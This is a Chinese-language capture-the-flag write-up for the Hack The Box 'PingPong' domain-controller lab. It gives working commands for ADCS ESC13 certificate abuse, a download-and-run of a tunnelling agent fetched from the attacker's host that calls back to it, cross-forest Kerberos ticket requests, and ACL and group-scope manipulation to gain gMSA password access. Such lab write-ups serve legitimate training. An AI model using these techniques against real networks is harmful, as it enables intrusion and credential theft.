---
title: "HTB-PingPong"
date: 2026-12-21T00:04:14+08:00
draft: false
slug: "HTB-PingPong"
url: "/HTB-PingPong/"
description: "靶机不错"
categories: ["HTB"]
tags: ["学习笔记"]
---

![218](asert/Pasted%20image%2020261220132938.png)

# HTB-PingPong

As is common in real life pentests, you will start the PingPong box with credentials for the following account c.roberts / AssumedBreach123

# 1.1 端口扫描

先扫一下开放端口

```
┌──(root㉿kali)-[~]
└─# nmap -Pn -p- --min-rate 5000 --open -oN allports.txt 10.129.245.56
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-20 00:26 EST
Nmap scan report for 10.129.245.56
Host is up (0.38s latency).
Not shown: 65514 filtered tcp ports (no-response)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
2179/tcp  open  vmrdp
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
49664/tcp open  unknown
49670/tcp open  unknown
55017/tcp open  unknown
55159/tcp open  unknown
55163/tcp open  unknown
55178/tcp open  unknown
61675/tcp open  unknown

Nmap done: 1 IP address (1 host up) scanned in 82.07 seconds
```

深入探测
```
┌──(root㉿kali)-[~]
└─# nmap -Pn -p 53,88,135,139,389,445,464,593,636,2179,3268,3269,5985,9389 -sCV 10.129.245.56 -oN services.txt
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-20 00:31 EST
Nmap scan report for 10.129.245.56
Host is up (0.51s latency).

PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-20 13:31:49Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: ping.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING
| Not valid before: 2026-04-20T18:54:50
|_Not valid after:  2106-04-20T18:54:50
|_ssl-date: TLS randomness does not represent time
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: ping.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING
| Not valid before: 2026-04-20T18:54:50
|_Not valid after:  2106-04-20T18:54:50
|_ssl-date: TLS randomness does not represent time
2179/tcp open  vmrdp?
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: ping.htb0., Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING
| Not valid before: 2026-04-20T18:54:50
|_Not valid after:  2106-04-20T18:54:50
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: ping.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING
| Not valid before: 2026-04-20T18:54:50
|_Not valid after:  2106-04-20T18:54:50
|_ssl-date: TLS randomness does not represent time
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp open  mc-nmf        .NET Message Framing
Service Info: Host: DC1; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
| smb2-time:
|   date: 2026-12-20T13:32:37
|_  start_date: N/A
|_clock-skew: 7h59m59s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 115.57 seconds

```

根据扫描结果可以得到
- **主机名**：`DC1`
- **域名**：`ping.htb`（证书里有 `dc1.ping.htb`、`ping.htb`）
- **角色**：明显是一台 Windows 域控制器（开了 Kerberos 88、LDAP 389/636、Global Catalog 3268/3269、ADWS 9389 等）
- **DNS**：Simple DNS Plus
- **SMB**：要求签名（Message signing enabled and required）
- **时间偏差**：约 8 小时（`clock-skew: 7h59m59s`）

写入
```
echo "10.129.245.56 dc1.ping.htb ping.htb dc1" | sudo tee -a /etc/hosts
```

然后此处就先跑命令和靶机时间同步一下，省的又遇到上几次遇到的时间问题😄

```
sudo ntpdate -u dc1.ping.htb
```

配置好kerberos，防止走歪

```
┌──(root㉿kali)-[~]
└─# cat /etc/krb5.conf
[libdefaults]
    default_realm = PING.HTB
    dns_lookup_kdc = false
    dns_lookup_realm = false
    dns_canonicalize_hostname = false
    rdns = false
    udp_preference_limit = 1

[realms]
    PING.HTB = {
        kdc = dc1.ping.htb
        admin_server = dc1.ping.htb
        default_domain = ping.htb
    }
    PONG.HTB = {
        kdc = dc2.pong.htb
        admin_server = dc2.pong.htb
    }

[domain_realm]
    .ping.htb = PING.HTB
    ping.htb = PING.HTB
    .pong.htb = PONG.HTB
    pong.htb = PONG.HTB
```

# 1.2 初始凭据探测

```
┌──(root㉿kali)-[~]
└─# nxc smb 10.129.245.56 -u c.roberts -p AssumedBreach123
SMB         10.129.245.56   445    10.129.245.56    [*]  x64 (name:10.129.245.56) (domain:10.129.245.56) (signing:True) (SMBv1:False) (NTLM:False)
SMB         10.129.245.56   445    10.129.245.56    [-] 10.129.245.56\c.roberts:AssumedBreach123 STATUS_NOT_SUPPORTED
```

STATUS_NOT_SUPPORTED不支持说是，而且有那个NTLMflase，说明是服务器不支持NTLM认证
换走kerberos

## 1.2.1 申请 TGT 与 ccache

先清掉旧缓存，拿到 c.roberts 的 TGT：

```
┌──(root㉿kali)-[~]
└─# rm -f c.roberts.ccache
  getTGT.py 'ping.htb/c.roberts:AssumedBreach123' -dc-ip 10.129.245.56
  export KRB5CCNAME=/root/c.roberts.ccache
  klist -c /root/c.roberts.ccache
[*] Saving ticket in c.roberts.ccache
Ticket cache: FILE:/root/c.roberts.ccache
Default principal: c.roberts@PING.HTB

Valid starting       Expires              Service principal
12/20/2026 09:17:44  12/20/2026 19:17:44  krbtgt/PING.HTB@PING.HTB
        renew until 12/21/2026 09:17:33
```

这里踩了两个坑：
- 开头 `date` 显示的是 EST，而靶机/nmap 是 UTC，看着差 8 小时以为 ntpdate 没成功。其实 `ntpdate` 的 `CLOCK: time stepped by 28800` 已经调好了，太难绷了😅Kerberos 看的是 UTC 时间戳，不看时区显示。用 `date -u` 和 `nmap smb2-time` 对比，误差几秒到几十秒都正常
- `getTGT.py` 的 `pkg_resources is deprecated` 只是警告，看到 `[*] Saving ticket` 就说明成功了

# 1.3 基础信息收集

拿到有效域身份后，先把普通域用户能查的东西一次性收集完，看一下路线

## 1.3.1 SMB 共享与密码策略

```
┌──(root㉿kali)-[~]
└─# nxc smb dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --shares --pass-pol | tee logs/smb.txt
SMB  dc1.ping.htb  445  dc1  [*] x64 (name:dc1) (domain:ping.htb) (signing:True) (SMBv1:False) (NTLM:False)
SMB  dc1.ping.htb  445  dc1  [+] ping.htb\c.roberts:AssumedBreach123
SMB  dc1.ping.htb  445  dc1  [*] Enumerated shares
SMB  dc1.ping.htb  445  dc1  Share      Permissions  Remark
SMB  dc1.ping.htb  445  dc1  ADMIN$                  Remote Admin
SMB  dc1.ping.htb  445  dc1  C$                      Default share
SMB  dc1.ping.htb  445  dc1  IPC$       READ         Remote IPC
SMB  dc1.ping.htb  445  dc1  NETLOGON   READ         Logon server share
SMB  dc1.ping.htb  445  dc1  SYSVOL     READ         Logon server share
...
Minimum password length: 7
Password history length: 24
Maximum password age: 41 days 23 hours 53 minutes
Password Complexity Flags: 000001
Domain Password Complex: 1
Reset Account Lockout Counter: 30 minutes
Locked Account Duration: 30 minutes
Account Lockout Threshold: None
```

共享全是域控默认共享，没有可写共享，也没有文件泄露
密码策略：长度至少 7、复杂度开启、历史 24 次、**Account Lockout Threshold: None**，也就是没有锁定阈值，理论上可以无限密码喷洒/爆破，不过当前 Kerberoast/AS-REP 都没有目标，先记下来

## 1.3.2 LDAP：Kerberoast / AS-REP / gMSA

```
┌──(root㉿kali)-[~]
└─# nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k \
  --kerberoast logs/kerb.txt --asreproast logs/asrep.txt --gmsa
LDAP   dc1.ping.htb  389  DC1  [+] ping.htb\c.roberts:AssumedBreach123
LDAPS  dc1.ping.htb  636  DC1  No entries found!
LDAPS  dc1.ping.htb  636  DC1  [*] Skipping disabled account: krbtgt
LDAPS  dc1.ping.htb  636  DC1  [*] Total of records returned 0
LDAPS  dc1.ping.htb  636  DC1  [*] Getting GMSA Passwords
LDAPS  dc1.ping.htb  636  DC1  Account: gMSA$   NTLM: <no read permissions>   PrincipalsAllowedToReadPassword: []
```
分析
`No entries found!` 是 AS-REP Roast 没找到无预认证用户
`Total of records returned 0` 是 Kerberoast 没找到有 SPN 的可 roast 账户（krbtgt 被跳过）
DC1 上存在 gMSA `gMSA$`，但 c.roberts 读不了密码，`PrincipalsAllowedToReadPassword: []` 也没配置任何可读主体。先记录在“待验证线索”里，它不是当前能走的路，后面知道这是干扰项

## 1.3.3 `--dc-list` 报错（NetExec 的一个小坑）

```
┌──(root㉿kali)-[~]
└─# nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --dc-list
...
ValueError: nameserver dc1.ping.htb is not a dns.nameserver.Nameserver instance or
text form, IP address, nor a valid https URL
```

这是 NetExec 这个版本的问题：`dc_list` 里直接把 `self.host` 当成 DNS nameserver 传给了 dnspython，而我们目标是主机名 `dc1.ping.htb`，dnspython 要求 nameserver 必须是 IP
修复：目标改成 IP，或者显式给 `--dns-server`
```
nxc ldap 10.129.245.56 -u c.roberts -p AssumedBreach123 -k --dc-list
# 或者
nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --dc-list --dns-server 10.129.245.56
┌──(root㉿kali)-[/opt/rusthound]
└─# nxc ldap 10.129.245.56 -u c.roberts -p AssumedBreach123 -k --dc-list
LDAP        10.129.245.56   389    DC1              [*] None (name:DC1) (domain:ping.htb)
LDAP        10.129.245.56   389    DC1              [+] ping.htb\c.roberts:AssumedBreach123
LDAP        10.129.245.56   389    DC1              dc1.ping.htb = 10.129.245.56
LDAP        10.129.245.56   389    DC1              dc1.ping.htb = 192.168.2.1
```

有另一个林 `pong.htb`，DC2 是内网 `192.168.2.2`

## 1.3.4 用户 / 组 / 计算机枚举

```
┌──(root㉿kali)-[~]
└─# nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --users --groups --computers
[*] Enumerated 25 domain users: ping.htb
...
C.Roberts  2025-12-28 03:14:52  0  Junior IT Technician
...
[*] Total records returned: 2
DC1$
gMSA$
```

用户里比较有信息量的 description：M.Russell（IT manager）、G.Lorents（IT Support Specialist）、Z.Iskam（IT Director）、C.Roberts（Junior IT Technician）、P.Klain（Senior IT Technician）等，说明 IT 组是重点部门，c.roberts 确实在 IT 条线上，大部分用户 BadPW 都是 0，没有明显锁定/活跃线索

| 组名              | membercount | 备注                              |
| --------------- | ----------- | ------------------------------- |
| TempWinRMAccess | 0           | **空组，自定义名字，和后面 ADCS 模板关联，重点记下** |
| IT              | 8           | c.roberts 所属的自定义组               |
| CA Managers     | 3           | 证书服务管理相关，后面跨林回 ping 时是关键桥       |
| HR              | 7           | 业务组，噪音                          |
| Finance         | 6           | 业务组，噪音                          |

计算机对象只有 `DC1$` 和 `gMSA$`，gMSA 在 AD 里本身就是计算机类对象

## 1.3.5 ADCS 服务发现

```
┌──(root㉿kali)-[~]
└─# nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k -M adcs | tee logs/adcs.txt
ADCS  dc1.ping.htb  389  DC1  [*] Starting LDAP search with search filter '(objectClass=pKIEnrollmentService)'
ADCS  dc1.ping.htb  389  DC1  Found PKI Enrollment Server: dc1.ping.htb
ADCS  dc1.ping.htb  389  DC1  Found CN: ping-DC1-CA
```

域里确实装了 ADCS，CA 名字是 `ping-DC1-CA`。ADCS 的漏洞在 LDAP 对象里（证书模板、CA、ACL）
## 1.3.6 Certipy 枚举模板：发现 ESC13

```
┌──(root㉿kali)-[~]
└─# certipy-ad find -vulnerable -stdout -k -dc-ip 10.129.245.56 \
  -target dc1.ping.htb -dc-host dc1.ping.htb | tee logs/certipy-find.txt
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 35 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 13 enabled certificate templates
[*] Finding issuance policies
[*] Found 20 issuance policies
[*] Found 1 OID linked to a template
[*] Retrieving CA configuration for 'ping-DC1-CA' via RRP
[-] Failed to connect to remote registry: SMB SessionError: code: 0xc000000d - STATUS_INVALID_PARAMETER
[!] Failed to get CA configuration for 'ping-DC1-CA' via RRP: 'NoneType' object has no attribute 'request'
[!] Could not retrieve configuration for 'ping-DC1-CA'
[*] Checking web enrollment for CA 'ping-DC1-CA' @ 'dc1.ping.htb'
[!] Error checking web enrollment: [Errno 111] Connection refused
...
Certificate Templates
  0
    Template Name                       : TemporaryWinRM
    Display Name                        : Temporary WinRM
    Certificate Authorities             : ping-DC1-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireUpn
                                          SubjectRequireDirectoryPath
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
                                          AutoEnrollment
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Issuance Policies                   : 1.3.6.1.4.1.311.21.8.5808481.4086498.12600997.2067446.8927163.214.489503.1996623
    Linked Groups                       : CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb
    Permissions
      Enrollment Permissions
        Enrollment Rights               : PING.HTB\Domain Admins
                                          PING.HTB\Domain Users
                                          PING.HTB\Enterprise Admins
    [+] User Enrollable Principals      : PING.HTB\Domain Users
    [!] Vulnerabilities
      ESC13                             : Template allows client authentication and issuance policy is linked to group 'CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb'.
```

解读 `TemporaryWinRM` 这张模板
1. 模板名是自定义的 `Temporary WinRM`，不是系统默认模板
2. `Enrollment Rights` 包含 `PING.HTB\Domain Users`，`User Enrollable Principals: PING.HTB\Domain Users`，说明 c.roberts 现在就能申请
3. `Client Authentication = True`，EKU 支持客户端认证，签出来的证书可以做 PKINIT
4. `Enrollee Supplies Subject = False`，所以它不是 ESC1
5. `Requires Manager Approval = False`、`Authorized Signatures Required = 0`，申请即签发
6. 关键：`Issuance Policies` 是 OID `1.3.6.1.4.1.311.21.8...`，`Linked Groups` 指向 `CN=TempWinRMAccess`这个组正好就是前面枚举出来的 membercount=0 的空组
就是 ESC13的原理：AD 的 AMA（Authentication Mechanism Assurance）允许证书模板带颁发策略 OID，OID 对象通过 `msDS-OIDToGroupLink` 链接到一个组（这个组要求是空组）。用这张证书做 PKINIT 时，KDC 会把链接组的 SID 注入 TGT 的 PAC。用户本身的 memberOf 不变，组也还是空的，只有证书登录出来的票据里多这个组🤔
所以这么打
```
c.roberts 申请 TemporaryWinRM 证书
  → PKINIT 得到 TGT（PAC 里多出 TempWinRMAccess）
  → 这个组应该有 WinRM 权限（组名 + 5985 端口开放）
  → 登录 DC1
```

# 2.1 ESC13

```
┌──(root㉿kali)-[~]
└─# sudo /root/synctime.sh
  KRB5CCNAME=/root/c.roberts.ccache certipy-ad req -k -no-pass -u c.roberts@ping.htb \
    -dc-ip 10.129.245.56 -target dc1.ping.htb -target-ip 10.129.245.56 \
    -dc-host dc1.ping.htb -ca ping-DC1-CA -template TemporaryWinRM
DC time: 2026-12-20T15:43:19
Sun Dec 20 03:43:19 PM UTC 2026
Sun Dec 20 03:43:19 PM UTC 2026
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 18
[*] Successfully requested certificate
[*] Got certificate with UPN 'C.Roberts@ping.htb'
[*] Certificate object SID is 'S-1-5-21-750635624-2058721901-1932338391-2617'
[*] Saving certificate and private key to 'c.roberts.pfx'
[*] Wrote certificate and private key to 'c.roberts.pfx'

┌──(root㉿kali)-[~]
└─# sudo /root/synctime.sh
DC time: 2026-12-20T15:43:47
Sun Dec 20 03:43:47 PM UTC 2026
Sun Dec 20 03:43:47 PM UTC 2026

┌──(root㉿kali)-[~]
└─# certipy-ad auth -pfx c.roberts.pfx -dc-ip 10.129.245.56 -domain ping.htb -username c.roberts
Certipy v5.0.2 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'C.Roberts@ping.htb'
[*]     Security Extension SID: 'S-1-5-21-750635624-2058721901-1932338391-2617'
[*] Using principal: 'c.roberts@ping.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'c.roberts.ccache'
File 'c.roberts.ccache' already exists. Overwrite? (y/n - saying no will save with a unique filename): y
[*] Wrote credential cache to 'c.roberts.ccache'
[*] Trying to retrieve NT hash for 'c.roberts'
[*] Got hash for 'c.roberts@ping.htb': aad3b435b51404eeaad3b435b51404ee:2475be69d40e815588a85fd89c7a439d
```

certipy 顺手把 NT hash 也打出来，但因为 NTLM 被禁，这个 hash 没什么用，真正有用的是新的 ccache —— 这个 TGT 的 PAC 里多了 `TempWinRMAccess` 组

用这个新票据登录 WinRM
```
evil-winrm -i dc1.ping.htb -r ping.htb
```
![](asert/Pasted%20image%2020261220155025.png)

确认一下组身份看看是不是加进去了

![](asert/Pasted%20image%2020261220155515.png)

# 3.1 代理

上传代理工具

```
*Evil-WinRM* PS C:\ProgramData> curl.exe -o sa.exe http://10.10.16.2:8000/windows_x64_agent.exe
curl.exe :   % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
    + CategoryInfo          : NotSpecified: (  % Total    % ...  Time  Current:String) [], RemoteException
    + FullyQualifiedErrorId : NativeCommandError
                                 Dload  Upload   Total   Spent    Left  Speed  0     0    0     0    0     0      0      0 --:--:-- --:--:-- --:--:--     0  0     0    0     0    0     0      0      0 --:--:-- --:--:-- --:--:--     0  2 2225k    2 63262    0     0  52326      0  0:00:43  0:00:01  0:00:42 52325  8 2225k    8  189k    0     0  81890      0  0:00:27  0:00:02  0:00:25 81885 21 2225k   21  481k    0     0   144k      0  0:00:15  0:00:03  0:00:12  144k 31 2225k   31  709k    0     0   162k      0  0:00:13  0:00:04  0:00:09  162k 42 2225k   42  945k    0     0   175k      0  0:00:12  0:00:05  0:00:07  190k 58 2225k   58 1299k    0     0   206k      0  0:00:10  0:00:06  0:00:04  243k 77 2225k   77 1725k    0     0   237k      0  0:00:09  0:00:07  0:00:02  314k100 2225k  100 2225k    0     0*Evil-WinRM* PS C:\ProgramData> .\sa.exe -c 10.10.16.2:9999 -s PingPong2026 --reconnect 10
```

![](asert/Pasted%20image%2020261220164512.png)

测试代理

```
┌──(root㉿kali)-[~]
└─# grep -E '^(socks5|socks4)' /etc/proxychains4.conf | tail -3
socks5 127.0.0.1 1080

┌──(root㉿kali)-[~]
└─# proxychains4 -q nxc smb 192.168.2.2
SMB         192.168.2.2     445    192.168.2.2      [*]  x64 (name:192.168.2.2) (domain:192.168.2.2) (signing:True) (SMBv1:False) (NTLM:False)

┌──(root㉿kali)-[~]
└─# echo '192.168.2.2 dc2.pong.htb pong.htb dc2' | sudo tee -a /etc/hosts
192.168.2.2 dc2.pong.htb pong.htb dc2

```

# 3.2 跨林认证与pong.htb枚举

直接用c.roberts的账号密码去连DC2

```
┌──(root㉿kali)-[~]
└─# proxychains4 -q nxc smb dc2.pong.htb -u c.roberts -p AssumedBreach123 -d ping.htb -k
SMB         dc2.pong.htb    445    dc2              [*]  x64 (name:dc2) (domain:pong.htb) (signing:True) (SMBv1:False) (NTLM:False)
SMB         dc2.pong.htb    445    dc2              [+] ping.htb\c.roberts:AssumedBreach123
```

因为ping和pong之间是双向林信任，所以用这个去DC2请求服务票，DC2的KDC发现不是自己用户的域，就会通过信任返回，然后给出一张`cifs/dc2.pong.htb@PONG.HTB` 的服务票，而且里面写了c.roberts来自Ping的SID

所以我们进行取票，这一步是取跨域 TGT / Referral Ticket，作用是告诉对方域：“这个人是我这边的用户，请你给他发服务票”，就相当于将军令，我是谁谁那来的

```
┌──(root㉿kali)-[~]
└─# KRB5CCNAME=c.roberts.ccache impacket-getST -k -no-pass -dc-ip 10.129.245.56 \
  -spn 'krbtgt/PONG.HTB' 'ping.htb/c.roberts'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Getting ST for user
[*] Saving ticket in c.roberts@krbtgt_PONG.HTB@PING.HTB.ccache
```

然后我们用在自己域取到的转介票，去拿DC2里的服务票

```
┌──(root㉿kali)-[~]
└─# KRB5CCNAME=/root/c.roberts@krbtgt_PONG.HTB@PING.HTB.ccache proxychains4 -q impacket-getST \
  -k -no-pass -dc-ip 192.168.2.2 -spn 'ldap/dc2.pong.htb' 'pong.htb/c.roberts@ping.htb'
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Getting ST for user
[*] Saving ticket in c.roberts@ping.htb@ldap_dc2.pong.htb@PONG.HTB.ccache
```

# 3.3 对DC2枚举

SMB 共享仍是默认
```
┌──(root㉿kali)-[~]
└─# proxychains4 -q nxc smb dc2.pong.htb -u c.roberts -p AssumedBreach123 -d ping.htb -k --shares
SMB         dc2.pong.htb    445    dc2              [*]  x64 (name:dc2) (domain:pong.htb) (signing:True) (SMBv1:False) (NTLM:False)
SMB         dc2.pong.htb    445    dc2              [+] ping.htb\c.roberts:AssumedBreach123
SMB         dc2.pong.htb    445    dc2              [*] Enumerated shares
SMB         dc2.pong.htb    445    dc2              Share           Permissions     Remark
SMB         dc2.pong.htb    445    dc2              -----           -----------     ------
SMB         dc2.pong.htb    445    dc2              ADMIN$                          Remote Admin
SMB         dc2.pong.htb    445    dc2              C$                              Default share
SMB         dc2.pong.htb    445    dc2              IPC$            READ            Remote IPC
SMB         dc2.pong.htb    445    dc2              NETLOGON        READ            Logon server share
SMB         dc2.pong.htb    445    dc2              SYSVOL          READ            Logon server share

┌──(root㉿kali)-[~]
└─# proxychains4 -q nxc ldap dc2.pong.htb -u c.roberts -p AssumedBreach123 -d ping.htb -k \
  --kerberoast logs/kerb-pong.txt --asreproast logs/asrep-pong.txt --gmsa
LDAP        dc2.pong.htb    389    dc2.pong.htb     [-] LDAPs connection to ldaps://dc2.pong.htb failed - (-1, 'Unexpected EOF')
LDAP        dc2.pong.htb    389    dc2.pong.htb     [-] Even if the port is open, LDAPS may not be configured
```


```
┌──(root㉿kali)-[~]
└─# proxychains4 -q bloodyAD --host dc2.pong.htb -d pong.htb -k get writable | tee /root/logs/pong-writable.txt

distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=pong,DC=htb
permission: WRITE

distinguishedName: CN=gMSA Managers,CN=Users,DC=pong,DC=htb
DACL: WRITE

distinguishedName: DC=pong.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=pong,DC=htb
permission: CREATE_CHILD

distinguishedName: DC=_msdcs.pong.htb,CN=MicrosoftDNS,DC=ForestDnsZones,DC=pong,DC=htb
permission: CREATE_CHILD

┌──(root㉿kali)-[~]
└─# proxychains4 -q nxc ldap dc2.pong.htb --use-kcache --groups "gMSA Managers"
LDAP        dc2.pong.htb    389    DC2              [*] None (name:DC2) (domain:pong.htb)
LDAP        dc2.pong.htb    389    DC2              [-] pong.htb\ from ccache 52e
LDAP        dc2.pong.htb    389    DC2              [-] Error in searchRequest -> operationsError: 000004DC: LdapErr: DSID-0C090D5C, comment: In order to perform this operation a successful bind must be completed on the connection., data 0, v4f7c
LDAP        dc2.pong.htb    389    DC2              [-] Group gMSA Managers not found
```

SMB 共享还是默认那几项，没有能利用的文件共享。LDAP 枚举时 `--gmsa` 在连 LDAPS 636 的时候报 `Unexpected EOF`，连 Kerberos bind 都没走到，这是隧道上的 LDAPS/TLS 问题，先记着回头单独测 636
跨林 LDAP 这里踩了两个小坑，一开始直接 `nxc ldap` 报 `KDC_ERR_WRONG_REALM`，因为工具不会自动跟跨林 referral；后来手工 `getST` 能拿到 `krbtgt/PONG.HTB` 和 `ldap/dc2.pong.htb`，更简单的是用系统 Kerberos 的 `kvno ldap/dc2.pong.htb` 预热，把服务票直接加进 `/root/c.roberts.ccache`。另一个是 `nxc --use-kcache` 在这个组枚举上没绑上，输出 `pong.htb\ from ccache 52e`，不是组不存在，换成显式 `-u c.roberts -p ... -d ping.htb -k` 就好，怎么感觉所有的坑我都精准踩了呢😓

预热完跨林票之后 `bloodyAD get writable` 成功跑出来了，除了 `S-1-5-11` 和两个 DNS 区的默认项，多了一条很关键的 `CN=gMSA Managers,CN=Users,DC=pong,DC=htb` 的 `DACL: WRITE`。这个组本身是空的，但它是 gMSA 读权限的主体，普通用户对它出现 DACL WRITE 很反常；结合前面看到的 PING\IT 拥有这个组，应该就是通过 Owner 组的隐式 WriteDACL 拿到的写权限，下一步就是接管这个组

# 3.4 接管 gMSA Managers：WriteDACL 与组作用域转换

```
┌──(root㉿kali)-[~]
└─# export KRB5CCNAME=c.roberts.ccache
GRP='CN=gMSA Managers,CN=Users,DC=pong,DC=htb'
SID='S-1-5-21-750635624-2058721901-1932338391-2617'

┌──(root㉿kali)-[~]
└─# proxychains4 -q bloodyAD --host dc2.pong.htb -d pong.htb -k add genericAll "$GRP" "$SID"
[+] S-1-5-21-750635624-2058721901-1932338391-2617 has now GenericAll on CN=gMSA Managers,CN=Users,DC=pong,DC=htb

```

给 gMSA Managers 这个组“加一个后门权限”，让 c.roberts变成这个组对象的完全控制者
GRP='CN=gMSA Managers,CN=Users,DC=pong,DC=htb'是我们的目标对象。pong域里的这个组，本身看blood跑出来他是空的，但是他被授权可以读Pong_gMSA$的密码

SID='S-1-5-21-750635624-2058721901-1932338391-2617'就是我们c.roberts 的 SID

那么这时候我就有个疑问🤔为什么我们可以改这个组的权限呢？
因为 AD 里对象有一个 Owner，Owner默认拥有隐式的 WriteDACL 权限，也就是可以随时改对象的 ACL。这个组在BloodHound/背后的设计里 Owner 是 PING\IT 组，而 c.roberts 是 PING\IT的成员，所以他相当于以 Owner 组成员的身份拥有修改这个组 DACL 的能力。前面 bloodyAD，get writable 输出 CN=gMSA Managers ... DACL: WRITE 就是证据；这次 add genericAll，成功返回 [+] SID has now GenericAll on ... 也反过来证明这个写权限确实生效了

这样一来就说通了，然后GenericAll 的效果是对这个组对象本身拥有完全控制：可以改它的属性、改成员列表、改权限、改Owner

所以我们直接把自己加到这个组里，这样我们就有了读Pong_gMSA$ 的 msDS-ManagedPassword的权限，拿到gMSA的AES Key然后进一步利用

```
┌──(root㉿kali)-[~]
└─# proxychains4 -q bloodyAD --host dc2.pong.htb -d pong.htb -k get object "$GRP" --attr groupType

distinguishedName: CN=gMSA Managers,CN=Users,DC=pong,DC=htb
groupType: -2147483646

┌──(root㉿kali)-[~]
└─# proxychains4 -q bloodyAD --host dc2.pong.htb -d pong.htb -k set object "$GRP" groupType -v -2147483640
[+] CN=gMSA Managers,CN=Users,DC=pong,DC=htb's groupType has been updated

┌──(root㉿kali)-[~]
└─# proxychains4 -q bloodyAD --host dc2.pong.htb -d pong.htb -k set object "$GRP" groupType -v -2147483644
[+] CN=gMSA Managers,CN=Users,DC=pong,DC=htb's groupType has been updated

┌──(root㉿kali)-[~]
└─# proxychains4 -q bloodyAD --host dc2.pong.htb -d pong.htb -k add groupMember "$GRP" "$SID"
[+] S-1-5-21-750635624-2058721901-1932338391-2617 added to CN=gMSA Managers,CN=Users,DC=pong,DC=htb
```

gMSA Managers 原来是 Global 组，AD 不允许 Global 组包含外林用户，所以直接加c.roberts 被 ERROR_DS_GLOBAL_CANT_HAVE_CROSSDOMAIN_MEMBER 拦住；先把组作用域Global→Universal→DomainLocal 转换后，再按 SID 加成员就成功了

然后我有点搞不明白这个组作用域转换以及权限问题，这里去问了下ai，回答还是挺易懂的：

AD 里组作用域的规则本来是这样的：Global 组只能装本域的账户和 Global 组；Universal组可以装本林（同一个 forest）里任意域的账户和组，但不能装外林的；Domain Local组才能装来自其他域/其他林（通过信任）的账户。c.roberts 是ping.htb 这个林的用户，gMSAManagers 在 pong.htb，两个是不同的林，所以要把 c.roberts 塞进去，这个组必须是 DomainLocal
看数字就很直观：groupType 是一个位掩码，最高位 0x80000000
表示“安全组”，低位表示作用域：
-2147483646 = 0x80000002  Security + Global
-2147483640 = 0x80000008  Security + Universal
-2147483644 = 0x80000004  Security + Domain Local
AD 不允许 Global 直接改成 Domain Local，只能一段一段来，所以先Global→Universal，再Universal→DomainLocal。改的时候目录服务会检查当前组有没有成员之类的限制条件，我们这个组是空的，所以两次都顺利通过

谁有权限转？没有单独的“转换组”特权，本质上就是谁能写这个组对象的 groupType
